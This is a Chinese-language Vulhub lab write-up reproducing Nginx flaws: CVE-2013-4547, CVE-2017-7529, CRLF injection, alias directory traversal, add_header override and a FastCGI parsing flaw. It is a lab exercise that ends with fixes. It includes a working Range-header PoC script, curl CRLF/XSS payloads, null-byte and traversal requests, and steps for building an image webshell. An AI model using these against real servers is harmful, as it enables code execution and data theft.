---
title: Nginx
published: 2026-11-23T14:00:00+08:00
description: 全面解析 Nginx 常见的解析漏洞与配置错误漏洞。涵盖 CVE-2013-4547（文件名逻辑解析漏洞）、CVE-2017-7529（整数溢出越界读取缓存）、配置错误导致的 CRLF 注入、目录穿越、安全头覆盖，以及不当配置导致的 Nginx 解析漏洞。
image: images/Pasted image 20261114152609.png
tags:
  - Vulhub
  - CVE
category: Vulhub靶场
draft: false
pinned: false
lang: zh-CN
author: Ynm
comment: true
---

| 项目          | 详情                                                            |
| ----------- | ------------------------------------------------------------- |
| **攻击机**     | Kali Linux（IP：192.168.197.128）                                |
| **靶机**      | Ubuntu Server 24.04（IP：192.168.197.88）                        |
| **CVSS 评分** | CVE-2013-4547: 7.5（高危） / CVE-2017-7529: 5.3（中危） / 配置错误: 视场景而定 |
| **典型漏洞编号**  | CVE-2013-4547 / CVE-2017-7529 / 配置错误组合 / Nginx 解析漏洞           |
| **影响组件**    | Nginx 0.8.41 ~ 1.4.3 / Nginx 1.5.x 以前版本 / Nginx 各类错误配置        |
| **漏洞类型**    | 解析漏洞 / 越界读取 / CRLF 注入 / 目录穿越 / 权限绕过                           |
| **利用条件**    | 特定的 Nginx 版本 + FastCGI 配置 + 特定的 Location 规则或反代缓存配置            |
| **核心原理**    | URI 解析与实际文件系统处理不一致、Range 头整数溢出、变量信任与作用域覆盖机制缺陷                 |

## 一、漏洞原理

Nginx 作为一款高性能的 Web 服务器和反向代理服务器，其自身代码的安全性极高。但在实际应用中，**Nginx 与后端的配合（如 FastCGI）、特定版本的代码缺陷，以及运维人员的不当配置**，往往会引发严重的安全问题。本次复现涵盖以下几类：

1.  **CVE-2013-4547（文件名逻辑漏洞）**：Nginx 错误地解析了带有非法字符（空格、`\0`）的 URI。在关闭 `pathinfo` 的情况下，请求 `1.gif[0x20][0x00].php` 可以匹配 `\.php$` 从而进入 PHP 解析块，但 Nginx 传给 FastCGI 的 `SCRIPT_FILENAME` 却是 `1.gif `（带空格）。利用这一点可绕过黑名单上传限制，或通过路径穿越绕过基于目录的访问控制。
2.  **CVE-2017-7529（越界读取缓存）**：Nginx 在处理 HTTP `Range` 头时，若提供负数范围（如 `-600, -9223372036854774591`），会导致整数溢出。攻击者可以越界读取到缓存文件中的“文件头”和“HTTP 响应头”，可能导致敏感信息（如 Token、密钥）泄露。
3.  **配置错误漏洞组合**：
    *   CRLF 注入：在 `return 302 https://$host$uri;` 中，Nginx 会解码 `$uri`，导致 `%0d%0a` 注入换行符，从而劫持响应头（如注入 `Set-Cookie` 造成会话固定）。
    *   目录穿越：`alias` 配置未加 `/`（如 `location /files { alias /home/; }`），访问 `/files../` 可穿越到根目录。
    *   `add_header` 覆盖：子块（如 `location`）中的 `add_header` 会覆盖父块（`server`）中的 `add_header`，导致全局配置的 CSP 或 X-Frame-Options 头在特定路径下失效，引发 XSS。
4.  **Nginx 解析漏洞**：当配置为 `location ~ \.php$` 且未正确处理 `fastcgi_split_path_info` 时，请求 `file.jpg/.php` 会被 Nginx 交给 FastCGI 解析，导致上传的图片马被当成 PHP 代码执行。
---
## 二、漏洞复现

### 1. CVE-2013-4547（文件名逻辑解析漏洞）

该漏洞的成因是 Nginx 在解析 URI 时，由于对特殊字符（空格、`\0` 截断符）的处理不当，导致权限校验和文件解析结果不一致。

举个例子，比如，Nginx 匹配到.php 结尾的请求，就发送给 fastcgi 进行解析，常见的写法如下：

```text wrap
location ~ \.php$ {
    include        fastcgi_params;
    fastcgi_pass   127.0.0.1:9000;
    fastcgi_index  index.php;
    fastcgi_param  SCRIPT_FILENAME  /var/www/html$fastcgi_script_name;
    fastcgi_param  DOCUMENT_ROOT /var/www/html;
}
```
正常情况下（关闭 pathinfo 的情况下），只有.php 后缀的文件才会被发送给 fastcgi 解析。

而存在 CVE-2013-4547 的情况下，我们请求 `1.gif[0x20][0x00].php`，这个 URI 可以匹配上正则 `\.php$`，可以进入这个 Location 块；但进入后，Nginx 却错误地认为请求的文件是 `1.gif[0x20]`，就设置其为 `SCRIPT_FILENAME` 的值发送给 fastcgi。

fastcgi 根据 `SCRIPT_FILENAME` 的值进行解析，最后造成了解析漏洞。

所以，我们只需要上传一个空格结尾的文件，即可使靶机以 PHP 的格式解析该文件。

**复现步骤：**

**① 上传恶意图片马**  

启动靶场后访问 `http://192.168.197.88:8080/`，在浏览器中准备上传一个文件。利用 Burp Suite 抓包，将上传请求拦截。
- 将文件名修改为：`1.gif`（注意：**gif 后面必须加一个真实的空格**）。
- 将请求体（文件内容）修改为 `<?php phpinfo(); ?>`（或者是一句话木马）。
- 放行请求，确保文件成功上传到 `/uploadfiles/` 目录下。

![](images/Pasted%20image%2020261122215310.png)
**② 构造畸形请求触发解析**  

此时如果直接访问 `http://192.168.197.88:8080/uploadfiles/1.gif`，它依然只是图片。我们要访问 `1.gif` 并在其后注入空格和 `\0` 截断符，欺骗 Nginx。

1. 在 Burp Suite 中，访问`http://192.168.197.88:8080/uploadfiles/1.gif.php`，然后抓取该请求。
2. 将该请求发送到 **Repeater（重放器）**。
3. 右键请求区域，选择 **"Show in Hex"（以十六进制显示）**。
4. 找到 `1.gif` 后面的那个空格（十六进制为 `20`），将其替换为 `20 00`（即插入一个 `\0` 空字节，注意0x20是空格，0x00是 `\0`）。 
5. 修改后的十六进制应该类似：`... 1 . g i f 20 00 . p h p ...`。

![](images/Pasted%20image%2020261122220408.png)
**③ 发送请求验证执行**  
点击 **Send** 发送该请求。此时 Nginx 匹配到 `.php` 结尾，将请求交给了 FastCGI；但 FastCGI 在读取 `SCRIPT_FILENAME` 时被 `\0` 截断，实际解析的是 `1.gif`。由于我们上传的 `1.gif` 包含了 PHP 代码，最终 PHP 引擎执行了图片里的代码，页面成功回显 `phpinfo()` 的信息。

可见代码成功执行，后续将代码换成反弹shell即可，这里不再演示。
### 2. CVE-2017-7529（越界读取缓存漏洞）

Nginx 是一款 Web 服务器，当 Nginx 作为反向代理时，通常会缓存一些文件，特别是静态文件。缓存的内容存储在文件中，每个缓存文件包括`"文件头"`+`"HTTP 返回包头"`+`"HTTP 返回包体"`。如果二次请求命中了该缓存文件，则 Nginx 会直接将该文件中的`"HTTP 返回包体"`返回给用户。

Nginx 版本从 0.5.6 到 1.13.2 的 nginx range filter 模块存在整数溢出漏洞，当遇到特殊构造的请求时，会导致泄露敏感信息。

如果请求中包含 Range 头，Nginx 会根据请求中提供的 start 和 end 位置，返回指定长度的内容。然而，如果 start 和 end 位置为负数，例如 (-600, -9223372036854774591)，则可能读取到负位置的数据。如果这次请求又命中了缓存文件，则可能就可以读取到缓存文件中位于"HTTP 返回包体"前的`"文件头"`、`"HTTP 返回包头"`等内容。

使用目录下的poc.py脚本越界读取`"文件头"`+`"HTTP 返回包头"`：
```python wrap
#!/usr/bin/env python
import sys
import requests
if len(sys.argv) < 2:
    print("%s url" % (sys.argv[0]))
    print("eg: python %s http://your-ip:8080/" % (sys.argv[0]))
    sys.exit()
headers = {
    'User-Agent': "Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/42.0.2311.135 Safari/537.36 Edge/12.10240"
}
offset = 605
url = sys.argv[1]
file_len = len(requests.get(url, headers=headers).content)
n = file_len + offset
headers['Range'] = "bytes=-%d,-%d" % (n, 0x8000000000000000 - n)
r = requests.get(url, headers=headers)
print(r.text)
```

执行 `poc.py` 脚本：

```text wrap
python3 poc.py http://192.168.197.88:8080/
```

脚本会输出越界读取到的内容，可以看到缓存文件头（如 `KEY: http://...`）和 Nginx 返回的 HTTP 响应头被打印出来。
![](images/Pasted%20image%2020261122224138.png)

如果读取有误，请调整 poc.py 中的偏移地址（605）。
### 3. Nginx 配置错误导致漏洞

这个 Vulhub 环境包含三个由 Nginx 配置错误导致的漏洞。容器启动后将会监听 8080/8081/8082 三个端口，分别对应三种漏洞：`8080`（CRLF）、`8081`（目录穿越）、`8082`（add_header 覆盖）。

**① CRLF 注入 (8080端口)**

<u>（1）什么是 CRLF：</u>

CRLF 是 Carriage Return（回车） 和 Line Feed（换行） 的缩写。在计算机底层，它们分别对应两个不可见的控制字符：
- `\r`（CR）：在 URL 编码中表现为 `%0d`（十六进制 `0x0d`）。
- `\n`（LF）：在 URL 编码中表现为 `%0a`（十六进制 `0x0a`）。

在 HTTP 协议中，CRLF 扮演着非常重要的角色。 HTTP 请求头和响应头都是以 CRLF 作为每一行的结束标志，并且用两个连续的 CRLF（即 `\r\n\r\n`）来分隔“响应头”和“响应体”。

<u>（2）CRLF 注入漏洞的原理：</u>

当开发者将用户的输入直接拼接到 HTTP 的响应头中，并且没有对 `%0d` 和 `%0a` 进行过滤时，攻击者就可以强行插入一个换行符，从而“截断”原本的 HTTP 头部，并伪造出新的头部（例如注入 `Set-Cookie`）或者插入恶意的 HTML 代码（如 `<script>`），最终导致 XSS 等安全问题。

在这个靶场中，Nginx 配置了：
```text wrap
location / {
    return 302 https://$host$uri;                 #原本的目的是为了让http的请求跳转到https上
}
```

且 Nginx 默认会对 `$uri` 进行解码。因此当我们传入 `%0d%0a` 时，它会被还原为真实的换行符，导致 `Set-Cookie` 被成功注入到响应头中。

<u>（3）靶场实操：</u>

绕过浏览器的限制：如果直接在浏览器地址栏输入带有 `%0d%0a` 的 URL，现代浏览器会出于安全考虑自动拦截或转义它，导致发包失败。  
```text wrap
http://192.168.197.88:8080/%0d%0aSet-Cookie:%20a=1
```

`curl` 是一个命令行工具，它非常“老实”，会把你给的特殊字符原封不动地打包成 HTTP 请求发送过去。
```text wrap
curl -I http://192.168.197.88:8080/%0d%0aSet-Cookie:%20a=1
```

`-I` 参数的作用：只看头部，不看身体

`curl` 的 `-I`（大写 i，代表 Head）参数，作用是**告诉服务器：“我只要 HTTP 响应头（Response Headers），不要响应体（Body）”**。  因为 CRLF 注入攻击的最终目的，往往就是向 HTTP 响应头里“塞”入恶意内容（比如塞入一个 `Set-Cookie`，或者塞入 `Location` 导致跳转）。用 `-I` 可以最直观地看到最终拼装出来的头部长什么样，如果混在一堆 HTML 代码里，就很难看清了。
![](images/Pasted%20image%2020261122232258.png)
可以发现**在返回的报文中硬生生多出了一个 `Set-Cookie: a=1` 的独立响应头**。这就证明 CRLF 注入成功，我们拥有了篡改 HTTP 响应头的能力。

利用该技巧还可以构造 XSS：`http://192.168.197.88:8080/%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>alert(1)</script>`。

同样由于现代浏览器出于安全机制会拦截地址栏中含有 `%0d%0a` 的请求，我们需要使用 `curl` 命令行工具来原封不动地发送恶意 Payload：

```text wrap
curl -i "http://192.168.197.88:8080/%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>alert(1)</script>"
```

参数说明：在 `curl` 命令中，`-i`（小写，等同于 `--include`）的作用是：**在输出结果中包含 HTTP 响应头（Response Headers）**。
*   如果不加 `-i`，`curl` 默认只打印服务器的响应体（即网页源代码）。
*   加上 `-i` 后，它会将服务端返回的状态行、响应头以及响应体一并完整打印出来。这对于验证 CRLF 注入极其重要，因为我们需要直观地看到恶意内容是否成功进入了 HTTP 响应头。

(注：大写字母 -I 是只请求并查看响应头，而小写 -i 是查看头和体)

观察终端的输出，可以清晰地看到攻击成功的痕迹：

![](images/Pasted%20image%2020261122233249.png)
```http wrap
HTTP/1.1 302 Moved Temporarily
Server: nginx/1.13.0
Date: Sun, 22 Nov 2026 15:29:39 GMT
Content-Type: text/html
Content-Length: 161
Connection: keep-alive
Location: http://192.168.197.88:8080/
Content-Type: text/html              <-- 注入点 1

<script>alert(1)</script>            <-- 注入点 2

<html>
<head><title>302 Found</title></head>
<body bgcolor="white">
<center><h1>302 Found</h1></center>
<hr><center>nginx/1.13.0  
```

1. **响应头被篡改**：原本 `Location` 后面应该是跳转的地址，但由于我们传入了 `%0d%0a`，成功截断了 `Location`，并强行注入了 `Content-Type: text/html` 以及一个空行（由第二个 `%0d%0a` 产生）。
2. **响应体被注入**：因为空行的出现，后面的 `<script>alert(1)</script>` 成功脱离了响应头的范畴，变成了 HTML 响应体的一部分。

安全提示：如果受害者点击了构造好的恶意链接，攻击者就可以利用这种方式在目标域下执行任意的 JavaScript 代码，窃取用户的 Cookie 或实施钓鱼攻击。

**② 目录穿越 (8081端口)**

Nginx 在配置别名（Alias）的时候，如果忘记加 `/`，将造成一个目录穿越漏洞。

错误的配置文件示例：

```text wrap
location /files {
    alias /home/;                              #原本的目的是为了让用户访问到/home/目录下的文件
}
```

直接访问：
```text wrap
http://192.168.197.88:8081/files../
```
由于 `alias` 配置不当，成功列出的 `/home/` 的上一级目录（根目录）内容。
![](images/Pasted%20image%2020261122234843.png)

**③ add_header 被覆盖 (8082端口)**

在 Nginx 的配置中，存在一个容易被忽视的“继承陷阱”：当父块（如 `server` 级别）使用了 `add_header` 指令添加全局 HTTP 头时，**如果子块（如 `location` 级别）中使用了任何 `add_header` 指令，那么父块中的所有 `add_header` 都会被子块覆盖而彻底失效**（注意：是覆盖，而不是合并）。

在这个靶场中，开发者试图通过父块为全站添加 **CSP (Content Security Policy，内容安全策略)** 和 `X-Frame-Options` 头。
*   **CSP 是什么？** 它是一道由服务器下发给浏览器的“白名单”。它告诉浏览器：当前页面只能加载和执行哪些域名下的脚本、样式或图片。它是现代 Web 防御 XSS（跨站脚本攻击）最核心的一道防线。如果 CSP 设置为 `default-src 'self'`，那么即使是攻击者成功注入了 `<script>alert(1)</script>`，浏览器也会因为不符合白名单而拒绝执行。
*   **漏洞成因**：在 `/test2` 的 location 块中，开发者额外添加了一个 `X-Content-Type-Options nosniff` 头用于安全加固。但这一个小动作，直接导致父块的 CSP 全部失效。

```nginx wrap
# ====== 父块 (server 级别) ======
# 全局配置：为整站添加安全响应头
add_header Content-Security-Policy "default-src 'self'"; #CSP限制了只能从当前域加载，防御XSS
add_header X-Frame-Options DENY;             #拒绝页面被其他网站通过iframe嵌套，防止点击劫持


# ====== 子块 1 (location 级别) ======
# 该子块没有使用任何add_header指令,因此它会完美继承父块的CSP和X-Frame-Options，XSS无法执行
location = /test1 {
    rewrite ^(.*)$ /xss.html break;                  #将请求内部重写为包含恶意JS的xss.html
}


# ====== 子块 2 (location 级别) ======
#该子块使用了add_header指令，一旦子块有了add_header，父块的所有add_header都会彻底失效（被覆盖），导致原本的CSP防护消失
location = /test2 {
    add_header X-Content-Type-Options nosniff;     #用于防御MIME嗅探攻击的安全头
    rewrite ^(.*)$ /xss.html break;                #同样将请求内部重写为包含恶意JS的xss.html
}
```
依次访问test1和test2：
![](images/Pasted%20image%2020261123002326.png)

![](images/Pasted%20image%2020261123002522.png)

可以发现test2父块中的 `add_header` 全部失效，这样xss也可以被触发了（因为CSP也失效了）。
### 4. Nginx 解析漏洞（配置不当）

这个 Vulhub 环境包含一个漏洞，该漏洞与 Nginx、PHP 版本无关，属于用户配置不当造成的解析漏洞。

该漏洞存在的原因是 Nginx 在配置中对文件扩展名的处理方式。当请求一个具有多个扩展名的文件（如 `file.jpg.php`）时，Nginx 可能会根据最后一个扩展名来处理，即使该文件最初是作为图片上传的。

这种配置错误通常出现在以下 Nginx 配置中：

```nginx wrap
location ~ \.php$ {
    fastcgi_pass   127.0.0.1:9000;
    fastcgi_index  index.php;
    fastcgi_param  SCRIPT_FILENAME  /var/www/html$fastcgi_script_name;
    include        fastcgi_params;
}
```
当请求 `file.jpg/.php` 时，Nginx 会将其作为 PHP 文件处理并发送给 PHP-FPM 解析，尽管它实际上是一个图片文件。这种行为可以被利用来执行作为图片文件上传的恶意代码。

靶场启动后监听 `80` 端口。正常访问图片：
```text wrap
http://192.168.197.88/uploadfiles/nginx.png
```
![](images/Pasted%20image%2020261123105841.png)
在 URL 后追加 `/.php`，发现图片内容被当成 PHP 解析（页面回显 PHP 相关信息）：
```text wrap
http://192.168.197.88/uploadfiles/nginx.png/.php
```
![](images/Pasted%20image%2020261123105917.png)
结合上传功能，访问 `http://192.168.197.88/index.php` 上传图片马，利用该方法即可 GetShell。

首先使用下面的命令制作图片马：
```text wrap
copy /b 普通PNG图片.png + webshell.php 1.png

# 参数说明：
copy   : Windows 自带的复制/合并命令
/b     : 以二进制(Binary)模式进行合并（必须加，否则遇到特殊字符会截断文件）
+      : 将后面的文件追加到前面的文件末尾
1.png  : 最终生成的图片马文件名
```
![](images/Pasted%20image%2020261123135253.png)

然后在`http://192.168.197.88/index.php`页面上传图片马（1.png）：

![](images/Pasted%20image%2020261123135204.png)
访问`http://192.168.197.88/uploadfiles/fb5c81ed3a220004b71069645f112867.png`，即可查看上传的图片：
![](images/Pasted%20image%2020261123140157.png)

访问`http://192.168.197.88/uploadfiles/fb5c81ed3a220004b71069645f112867.png/.php`，即可让图片以php的形式解析：
![](images/Pasted%20image%2020261123140147.png)

使用蚁剑连接：
![](images/Pasted%20image%2020261123140253.png)

---
## 三、漏洞原理总结

| 漏洞类型              | 核心成因                               | 利用特征                    |
| :---------------- | :--------------------------------- | :---------------------- |
| **CVE-2013-4547** | URI 解析截断与文件系统不一致                   | 文件名带空格、`%00` 截断、绕过权限目录  |
| **CVE-2017-7529** | Range 头数值溢出，负索引越界                  | 构造负数 `Range` 读取缓存文件头部信息 |
| **CRLF 注入**       | Nginx 对 `$uri` 进行解码                | 注入 `%0d%0a` 篡改响应头       |
| **目录穿越**          | `alias` 指令缺少 `/` 闭合                | `/files../` 跳出指定目录      |
| **add_header 覆盖** | Nginx 配置继承机制缺陷                     | 特定路由下 CSP 等安全头丢失        |
| **Nginx 解析漏洞**    | 错误处理多扩展名 `fastcgi_split_path_info` | `file.jpg/.php` 被执行     |

**核心本质**：Nginx 的大部分漏洞都不是“内存溢出”级别的底层漏洞，而是**配置不当**（如别名未闭合、头信息覆盖）或**协议解析特性**（如 URI 解码、正则匹配优先级）引发的逻辑漏洞。在实战中，看到 Nginx 就可以多测试 `../` 穿越、CRLF 注入以及畸形后缀的解析。

---
## 四、修复方案

1. **及时升级版本**：修复 CVE-2013-4547 需升级至 1.5.7 及以上；修复 CVE-2017-7529 需升级至 1.13.3 及以上。
2. **规范 Nginx 配置**：
   *   `alias` 路径末尾务必带 `/`；
   *   处理 `$uri` 时避免直接拼接返回，或过滤 `%0d%0a`；
   *   在所有 `location` 中显式加上需要继承的安全头，或使用 `more_set_headers` 模块（OpenResty/Headers-More）来覆盖而不是覆盖全部。
3. **正确处理 PHP 路径**：在 FastCGI 配置中启用 `fastcgi_split_path_info` 并加上 `try_files $fastcgi_script_name =404;`，防止图片被解析为 PHP。
4. **限制上传目录**：将用户上传的文件存放在 Web 根目录之外，或禁止该目录下的脚本执行权限。
